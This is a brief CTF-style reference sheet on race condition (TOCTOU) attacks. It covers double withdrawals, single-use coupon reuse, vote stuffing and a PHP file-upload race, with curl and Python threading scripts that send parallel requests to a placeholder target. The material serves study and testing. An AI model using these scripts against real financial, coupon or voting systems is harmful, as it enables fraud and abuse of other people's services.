# Race Condition Reference

## Key Concepts
Race conditions occur when multiple requests are processed concurrently and the application fails to properly serialize access to shared resources (TOCTOU — Time of Check, Time of Use).

## Common Vulnerable Patterns

### 1. Balance/Credit Manipulation
```
# Send multiple withdrawal requests simultaneously
# Application checks balance, then deducts — but multiple checks happen before any deduction
POST /api/withdraw {"amount": 100}  (x10 simultaneously)
```

### 2. Coupon/Discount Code Reuse
```
# Apply same single-use coupon multiple times concurrently
POST /api/apply-coupon {"code": "ONEUSE"} (x10 simultaneously)
```

### 3. Vote/Like Manipulation
```
# Multiple vote requests at once bypass "one vote per user" check
POST /api/vote {"option": "A"} (x5 simultaneously)
```

### 4. File Upload Race
```
# Upload then access file before cleanup runs
POST /upload (file.php)
GET /uploads/file.php  # Must be fast before deletion job runs
```

## Exploitation Techniques

### Using curl
```bash
# Send 10 requests in parallel
for i in $(seq 1 10); do
  curl -X POST http://target/api/transfer -d "amount=100" &
done
wait
```

### Using Python
```python
import threading, requests

def send():
    requests.post('http://target/api/withdraw', data={'amount': 100})

threads = [threading.Thread(target=send) for _ in range(10)]
for t in threads: t.start()
for t in threads: t.join()
```

## Detection
- Perform action once → note result
- Perform same action 5-10 times simultaneously → compare results
- If total effect > single effect, race condition confirmed

## CTF Tips
- The flag is usually revealed when the race condition causes an impossible state
- Look for financial operations, voting systems, one-time-use tokens
- Timing is critical — use the same connection/session for all requests
